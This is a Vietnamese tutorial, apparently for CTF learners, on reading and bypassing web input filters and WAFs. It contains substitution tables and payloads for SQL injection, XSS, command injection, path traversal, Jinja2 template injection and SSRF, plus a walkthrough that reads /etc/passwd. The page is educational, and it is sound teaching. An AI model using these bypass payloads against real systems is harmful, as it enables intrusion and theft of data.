# Vượt bộ lọc

Tìm ra chỗ nguy hiểm thường không khó. Cái khó là lúc gửi payload quen thuộc thì bị chặn, và bạn không biết làm gì tiếp. Gốc của vấn đề thường nằm ở cách học: chúng ta nhớ payload như nhớ một chuỗi ký tự. Chuỗi đó không chạy là hết đường.

Trang này giúp bạn đổi cách nhìn: hiểu **vì sao** payload chạy, và **bộ lọc** đang làm gì với nó. Khi hiểu rồi, bạn tự chế được payload mới thay vì đi tìm một chuỗi "thần thánh" trên mạng.

![Bốn bước đọc bộ lọc](hinh-anh/doc-bo-loc-4-buoc.svg)

## Mục lục

- [Bộ lọc nằm ở đâu](#bộ-lọc-nằm-ở-đâu)
- [Mổ payload thành từng vai](#mổ-payload-thành-từng-vai)
- [Bốn bước đọc bộ lọc](#bốn-bước-đọc-bộ-lọc)
- [Các kiểu sai hay gặp của bộ lọc](#các-kiểu-sai-hay-gặp-của-bộ-lọc)
- [Bảng thay thế nhanh theo ký tự bị chặn](#bảng-thay-thế-nhanh-theo-ký-tự-bị-chặn)
- [Ví dụ đọc một bộ lọc từ đầu đến cuối](#ví-dụ-đọc-một-bộ-lọc-từ-đầu-đến-cuối)
- [Dò bộ lọc mà không làm phiền hệ thống](#dò-bộ-lọc-mà-không-làm-phiền-hệ-thống)
- [Cách ghi sổ tay để lần sau nhanh hơn](#cách-ghi-sổ-tay-để-lần-sau-nhanh-hơn)

## Bộ lọc nằm ở đâu

Payload của bạn có thể bị chặn ở nhiều chỗ. Biết nó bị chặn ở đâu là đã giải được một nửa:

| Nơi chặn | Dấu hiệu | Gợi ý |
|---|---|---|
| JavaScript trên trình duyệt | Không có request nào được gửi đi, hoặc form báo lỗi ngay lập tức | Bỏ qua trình duyệt, gửi thẳng bằng Burp Repeater |
| WAF hoặc proxy đứng trước ứng dụng | Trang chặn trông khác hẳn giao diện bài (403 kèm logo WAF, thông báo chung chung) | WAF hay chỉ đọc một số chỗ trong request, thử đổi chỗ đặt payload hoặc định dạng |
| Mã kiểm tra trong ứng dụng | Thông báo lỗi đúng giao diện bài, thường rất cụ thể ("tên tệp không hợp lệ") | Đây là chỗ hay có lỗi logic nhất |
| Hàm làm sạch (xoá hoặc thay ký tự) | Payload được chấp nhận nhưng hiện ra bị mất hoặc bị đổi một phần | Xem chính xác cái gì bị xoá, bị đổi |
| Cú pháp của nơi thực thi | Lỗi cú pháp, lỗi 500 | Tin vui: payload đã tới nơi, chỉ cần sửa cú pháp |

## Mổ payload thành từng vai

Payload nào cũng gồm vài phần, mỗi phần đóng một vai. Bị chặn phần nào thì chỉ thay **đúng phần đó** bằng thứ khác có **cùng vai trò**.

**SQL injection** `' OR 1=1-- -`

| Phần | Vai trò | Bị chặn thì thay bằng |
|---|---|---|
| `'` | Thoát khỏi chuỗi đang mở | Tìm chỗ không nằm trong chuỗi (tham số kiểu số, `ORDER BY`), hoặc dùng `\` để "ăn" dấu nháy đóng của tham số trước |
| `OR 1=1` | Điều kiện luôn đúng | `OR 2>1`, `OR 'a'='a'`, `\|\| 1` (MySQL), `OR true` |
| `-- -` | Vô hiệu phần câu lệnh phía sau | `#` (MySQL), `/*`, hoặc tự đóng nháy cho cân: `' OR '1'='1` |
| Dấu cách | Ngăn cách từ khoá | `/**/`, tab, xuống dòng, dấu ngoặc: `'OR(1)=(1)-- -` |

**XSS** `<img src=x onerror=alert(1)>`

| Phần | Vai trò | Bị chặn thì thay bằng |
|---|---|---|
| `<img` | Mở một thẻ tải được tài nguyên | `<svg`, `<video`, `<audio`, `<details`, `<input`, thẻ tự đặt tên |
| `src=x` | Làm cho việc tải tài nguyên thất bại | Với thẻ khác thì dùng sự kiện khác, không cần tải gì |
| `onerror` | Sự kiện tự kích hoạt | `onload` (svg), `ontoggle` (details), `onfocus` kèm `autofocus`, `onbegin` (svg animate) |
| `alert(1)` | Chứng minh chạy được JavaScript | `alert`1``, `print()`, `confirm(1)`, hoặc payload thật luôn |
| Dấu cách | Ngăn cách thẻ và thuộc tính | `/`: `<svg/onload=alert(1)>`, xuống dòng, tab |

**Command injection** `;cat /flag`

| Phần | Vai trò | Bị chặn thì thay bằng |
|---|---|---|
| `;` | Kết thúc lệnh cũ, bắt đầu lệnh mới | `\|`, `\|\|`, `&&`, `&`, xuống dòng `%0a`, `$(...)`, dấu backtick |
| `cat` | Chương trình đọc tệp | `tac`, `head`, `tail`, `more`, `nl`, `rev`, `base64`, `c'a't`, `/bin/c?t` |
| Dấu cách | Ngăn cách lệnh và đối số | `${IFS}`, `$IFS$9`, `<`, `{cat,/flag}` (chỉ bash), tab `%09` |
| `/flag` | Đích cần đọc | `/fl*`, `/f???`, `${PATH:0:1}flag` khi `/` bị chặn |

**Path traversal** `../../../etc/passwd`

| Phần | Vai trò | Bị chặn thì thay bằng |
|---|---|---|
| `..` | Đi lên thư mục cha | `%2e%2e`, `%252e%252e` (mã hoá hai lần), `....//` (khi `../` bị xoá một lượt) |
| `/` | Dấu phân cách thư mục | `%2f`, `%252f`, `\` (Windows), `..%c0%af` (máy chủ rất cũ) |
| `etc/passwd` | Tệp đích | Đường dẫn tuyệt đối `/etc/passwd` khi mã nối đường dẫn bằng `os.path.join` |

Muốn biết có những thứ nào cùng vai trò, hãy đọc **tài liệu cú pháp của chính "ngôn ngữ" đích** (đúng loại cơ sở dữ liệu, đúng loại shell, đúng template engine). Cheat sheet chỉ liệt kê những gì người khác đã nghĩ ra, còn tài liệu gốc cho bạn mọi khả năng.

## Bốn bước đọc bộ lọc

### Bước 1: Xem nó bị chặn kiểu gì

Mỗi kiểu phản ứng là một manh mối:

- **Báo lỗi riêng, mã 400 hoặc 403**: bộ lọc kiểm tra rồi từ chối cả request. Bạn cần tìm ra ký tự hay từ khoá nào làm nó kích hoạt.
- **Payload hiện lại nhưng mất một đoạn**: bộ lọc **xoá** chuỗi cấm. Kiểm tra xem nó xoá một lượt hay xoá đến khi hết.
- **Hiện lại nhưng bị biến đổi** (`'` thành `\'`, `<` thành `&lt;`): bộ lọc **escape**. Tìm ngữ cảnh mà ký tự bị escape không còn quan trọng.
- **Lỗi 500**: payload đã chạm tới nơi thực thi, chỉ sai cú pháp. Đây là tin vui.
- **Không khác gì cả**: có thể là lỗi "mù" (blind). Quan sát qua kênh khác như thời gian, thông báo lỗi, khác biệt đúng/sai.

### Bước 2: Thu nhỏ payload để tìm thủ phạm

Cắt đôi payload, gửi từng nửa, nửa nào còn bị chặn thì cắt đôi tiếp. Lặp lại tới khi còn mẩu nhỏ nhất vẫn bị chặn. Thường thủ phạm chỉ là **một ký tự hoặc một từ khoá**.

Ví dụ `<img src=x onerror=alert(1)>` bị chặn:

```text
<img src=x onerror=alert(1)>   -> chặn
<img src=x>                    -> qua
onerror=alert(1)               -> chặn
onerror=                       -> chặn
onerro=                        -> qua        => thủ phạm là "onerror"
onfoo=                         -> chặn       => thật ra bộ lọc chặn mọi "on...="
```

### Bước 3: Thử biến thể của đúng mẩu đó

Với mẩu bị chặn, thử lần lượt các biến thể:

- Đổi hoa thường: `OnErRoR`, `SeLeCt`.
- Mã hoá URL một lần, hai lần: `%27`, `%2527`.
- Mã hoá theo ngữ cảnh: HTML entity (`&#x27;`), escape của JavaScript (`\x27`, `'`), escape trong JSON (`'`).
- Ký tự Unicode tương đương: dấu nháy toàn chiều rộng `＇` (U+FF07) nếu ứng dụng chuẩn hoá Unicode.
- Chèn ký tự vào giữa: comment SQL, dấu nháy rỗng trong shell (`c''at`), ký tự null.
- Lồng chuỗi: `onerronerroror` khi bộ lọc xoá `onerror` một lượt.
- Thay bằng thứ cùng vai trò (xem [bảng thay thế](#bảng-thay-thế-nhanh-theo-ký-tự-bị-chặn)).

Nếu danh sách biến thể dài, bạn có thể đưa vào Burp Intruder, **giữ danh sách nhỏ** (vài chục dòng) và đặt độ trễ giữa các request. Xếp kết quả theo độ dài phản hồi, cái nào khác biệt thì xem trước.

### Bước 4: Ghép lại chỉ từ những mảnh đã lọt

Ghép payload hoàn chỉnh từ những mảnh đã qua được bộ lọc. Lúc ghép, payload có thể lỗi cú pháp. Đừng nản, hãy đọc thông báo lỗi để sửa dần cho đến khi chạy.

## Các kiểu sai hay gặp của bộ lọc

Bộ lọc tự viết hay sai theo vài kiểu lặp đi lặp lại. Khi gặp một payload lạ trong writeup, hãy tự hỏi "nó khai thác kiểu sai nào?", rồi ghi **kiểu sai** đó vào sổ thay vì chép chuỗi.

| Bộ lọc sai ở đâu | Cách vượt | Ví dụ |
|---|---|---|
| Xoá chuỗi cấm đúng một lượt | Lồng chuỗi, xoá xong vẫn còn | `....//` thành `../`, `SELSELECTECT` thành `SELECT`, `<scr<script>ipt>` thành `<script>` |
| Kiểm tra xong mới giải mã thêm một lần | Mã hoá thêm một lớp | `%252e%252e%252f` thành `../` sau hai lần giải mã |
| Danh sách chặn thiếu | Cách viết khác, cùng ý nghĩa | `127.1`, `2130706433`, `[::1]` thay cho `127.0.0.1`; `<details ontoggle>` thay cho `<img onerror>` |
| Chỉ chặn một kiểu hoa thường | Đổi hoa thường | `SeLeCt`, `.PhP`, `<SCRIPT>` |
| Chuẩn hoá Unicode sau khi kiểm tra | Dùng ký tự "na ná", được chuẩn hoá thành ký tự cấm | `＇` (U+FF07) thành `'` sau chuẩn hoá NFKC |
| Chỉ kiểm tra đầu hoặc đuôi chuỗi | Giữ phần hợp lệ, chèn payload vào giữa | `/var/www/images/../../../etc/passwd`, `anh.php.png` |
| Biểu thức chính quy thiếu neo `^...$` | Chỉ cần một đoạn hợp lệ ở đâu đó | Kiểm tra `[0-9.]+` nhưng không neo: `127.0.0.1;id` vẫn khớp |
| `^` và `$` được hiểu theo từng dòng | Dòng đầu hợp lệ, payload nằm ở dòng sau | Ruby mặc định hiểu `^ $` theo dòng; PHP, JavaScript, Python cũng vậy khi bật cờ `m`. Khi đó `127.0.0.1%0aid` vẫn khớp `^[0-9.]+$` |
| `$` chấp nhận một ký tự xuống dòng ở cuối | Thêm `%0a` vào cuối giá trị | Không cần cờ `m`, `$` của PHP và Python vẫn khớp `abc%0a`. Hữu ích khi giá trị bị nối tiếp vào một câu lệnh hay một dòng khác |
| Bộ lọc và nơi thực thi đọc dữ liệu khác nhau | Tìm cấu trúc mà hai bên hiểu khác nhau | `http://hop-le.com@127.0.0.1/`: bộ lọc tưởng host là `hop-le.com`, thực tế request đi tới `127.0.0.1` |
| Chỉ kiểm tra trên trình duyệt | Sửa request trong Burp | Thuộc tính `pattern`, `maxlength`, kiểm tra bằng JavaScript |
| Chỉ kiểm tra một số chỗ trong request | Đặt payload ở chỗ khác | Tham số lặp hai lần (`?id=1&id=PAYLOAD`), đưa vào cookie, header, body JSON thay vì query |
| Chỉ kiểm tra kiểu chuỗi | Gửi mảng hoặc object | `password[]=x`, `{"password":{"$ne":null}}`, `file[]=...` làm hàm kiểm tra báo lỗi rồi bị bỏ qua |
| WAF chỉ hiểu một định dạng | Đổi định dạng mà ứng dụng vẫn nhận | Form sang JSON, JSON sang XML, đổi `Content-Type`, gói payload trong `multipart` |
| Giới hạn độ dài | Chia nhỏ payload, dùng payload ngắn | Ghi payload ra tệp theo từng mẩu rồi chạy; dùng `$_GET[0]` để payload thật nằm ở tham số khác |

## Bảng thay thế nhanh theo ký tự bị chặn

Các bảng dưới đây gom những cách thay thế phổ biến nhất, chia theo ngữ cảnh. Chi tiết và giải thích đầy đủ nằm trong trang của từng nhóm lỗi.

### Dấu cách bị chặn

| Ngữ cảnh | Thay bằng |
|---|---|
| SQL | `/**/`, tab `%09`, xuống dòng `%0a`, `%0d`, `%0c`; hoặc dùng ngoặc để khỏi cần dấu cách: `'UNION(SELECT(1),(2))-- -` (không phải hệ nào cũng nhận ngoặc kiểu này) |
| Shell | `${IFS}`, `$IFS$9`, `<` (`cat</flag`), tab `%09`, `{cat,/flag}` (chỉ bash) |
| HTML/XSS | `/` giữa tên thẻ và thuộc tính: `<svg/onload=alert(1)>`; tab, xuống dòng |
| JavaScript | Comment `/**/`, dấu ngoặc, template literal |
| Jinja2 | Thường không cần dấu cách: `{{lipsum.__globals__}}`, `{%print(1)%}` |

### Dấu nháy bị chặn

| Ngữ cảnh | Thay bằng |
|---|---|
| SQL | Số hex `0x61646d696e` (MySQL), `CHAR(97,100,109,105,110)` (MySQL, MSSQL), `CHR(97)\|\|CHR(100)` (PostgreSQL, Oracle), `$$admin$$` (PostgreSQL); tham số kiểu số không cần nháy |
| Shell | Không cần nháy; dùng biến: `a=fl;b=ag;cat /$a$b` |
| JavaScript | Backtick `` `x` ``, `String.fromCharCode(120)`, `/x/.source` |
| Jinja2 | Lấy chuỗi từ chỗ khác trong request: `request.args.x` (gửi kèm `?x=giá_trị`), `request.cookies.x`, hoặc dựng chuỗi bằng `dict(abc=1)\|join` |

### Dấu chấm bị chặn

| Ngữ cảnh | Thay bằng |
|---|---|
| Jinja2 | `\|attr('ten')` hoặc `['ten']`: `''['__class__']` |
| JavaScript | `['ten']`: `window['alert'](1)`, `with(document)alert(cookie)` |
| Đường dẫn | `%2e` |
| Địa chỉ IP | Dạng số thập phân: `http://2130706433/` là `127.0.0.1` |

### Dấu gạch chéo bị chặn

| Ngữ cảnh | Thay bằng |
|---|---|
| Shell | `${PATH:0:1}` (bash), `${HOME:0:1}`, `$(printf '\57')` |
| Đường dẫn | `%2f`, `%252f`, `\` trên Windows |
| URL | Trình duyệt coi `\` như `/`: `https:\\ATTACKER` |

### Dấu ngoặc tròn bị chặn

| Ngữ cảnh | Thay bằng |
|---|---|
| JavaScript | Template literal có gắn hàm: `` alert`1` ``; `onerror=alert;throw 1`; `location='javascript:alert%281%29'` |
| SQL | `UNION SELECT 1,2` không cần ngoặc; dùng toán tử thay hàm khi có thể |
| Shell | Không cần ngoặc: `;cat /flag` |

### Từ khoá bị chặn

| Ngữ cảnh | Thay bằng |
|---|---|
| SQL | Hoa thường `SeLeCt`; lồng chuỗi `SELSELECTECT`; comment có phiên bản của MySQL `/*!50000UNION*/`; `UNION ALL SELECT`; `\|\|` thay `OR`, `&&` thay `AND` (MySQL); `LIKE`, `IN`, `BETWEEN`, `REGEXP` thay `=` |
| Shell | `c'a't`, `c"a"t`, `c\at`, `ca$@t`, `/bin/c?t`, `$(echo Y2F0\|base64 -d)` |
| JavaScript | Hoa thường cho tên thẻ HTML; `window['al'+'ert']`, `top[/al/.source+/ert/.source]`, `alert(1)`, `eval(atob('...'))` |
| Jinja2 | Nối chuỗi `'__cla'+'ss__'`, đảo ngược `'__ssalc__'\|reverse`, `'%c%c'\|format(95,95)`, escape `"\x5f\x5f"` |
| Đường dẫn | `....//`, `..././`, mã hoá hai lần |

## Ví dụ đọc một bộ lọc từ đầu đến cuối

Giả sử một trang xem ảnh có tham số `?img=cat.png`, đọc tệp từ thư mục `images/`.

```text
1. img=cat.png                     -> hiện ảnh con mèo (bình thường)
2. img=../../../../etc/passwd      -> "Không tìm thấy tệp"
3. img=../cat.png                  -> vẫn hiện ảnh con mèo!
```

Bước 3 là manh mối quan trọng nhất. Nếu `../` được giữ nguyên, `../cat.png` sẽ trỏ ra thư mục cha, nơi không có tệp `cat.png`, và phải báo lỗi. Việc nó vẫn hiện ảnh cho thấy `../` đã bị **xoá** trước khi đọc tệp. Bước 2 thất bại cũng vì thế: xoá hết `../` thì chỉ còn `etc/passwd`, tức là `images/etc/passwd`.

Câu hỏi tiếp theo: bộ lọc xoá **một lượt** hay xoá **lặp lại đến khi hết**? Một request là đủ để phân biệt:

```text
4. img=....//cat.png               -> "Không tìm thấy tệp"
```

- Nếu xoá lặp lại: `....//cat.png` thành `../cat.png` rồi thành `cat.png`, phải hiện ảnh.
- Nếu xoá một lượt: xoá `../` nằm giữa `....//` thì còn lại đúng một `../`, thành `../cat.png`, không tìm thấy tệp.

Kết quả "không tìm thấy" khớp với giả thuyết xoá một lượt. Giờ chỉ cần lồng chuỗi:

```text
5. img=....//....//....//....//etc/passwd   -> nội dung /etc/passwd
```

Điều quan trọng không phải là payload cuối cùng, mà là cách bạn **đặt giả thuyết về bộ lọc rồi kiểm chứng** bằng những request nhỏ, mỗi request trả lời đúng một câu hỏi. Ghi vào sổ: "bộ lọc xoá `../` một lượt, vượt bằng lồng chuỗi".

## Dò bộ lọc mà không làm phiền hệ thống

- Ưu tiên thử bằng tay trong Burp Repeater. Thường chỉ cần 10 đến 30 request là hiểu được bộ lọc.
- Khi cần thử nhiều biến thể, dùng danh sách **nhỏ và có chủ đích** (vài chục dòng), đặt độ trễ giữa các request.
- Không bắn những danh sách payload khổng lồ tải từ mạng. Vừa dễ bị chặn IP, vừa có thể làm chậm bài của mọi người, mà bạn cũng chẳng học được gì từ một payload "trúng" ngẫu nhiên.

## Cách ghi sổ tay để lần sau nhanh hơn

Mỗi lần vượt được một bộ lọc (hoặc đọc writeup thấy cách vượt hay), ghi một dòng theo mẫu:

```text
[Nhóm lỗi] Bộ lọc làm gì -> Kiểu sai -> Cách vượt -> Ví dụ
[Path]     Xoá "../" một lượt -> Xoá không lặp -> Lồng chuỗi -> ....//
[SSTI]     Chặn "_" và "." -> Chỉ lọc ký tự thô -> Lấy chuỗi từ request.args, dùng |attr -> ...
[SQLi]     Chặn dấu cách -> Danh sách thiếu -> Comment /**/ -> UNION/**/SELECT
```

Sau vài giải, sổ tay của bạn sẽ là một danh sách **kiểu sai** gọn gàng. Gặp bộ lọc mới, bạn chỉ cần dò xem nó rơi vào kiểu sai nào.
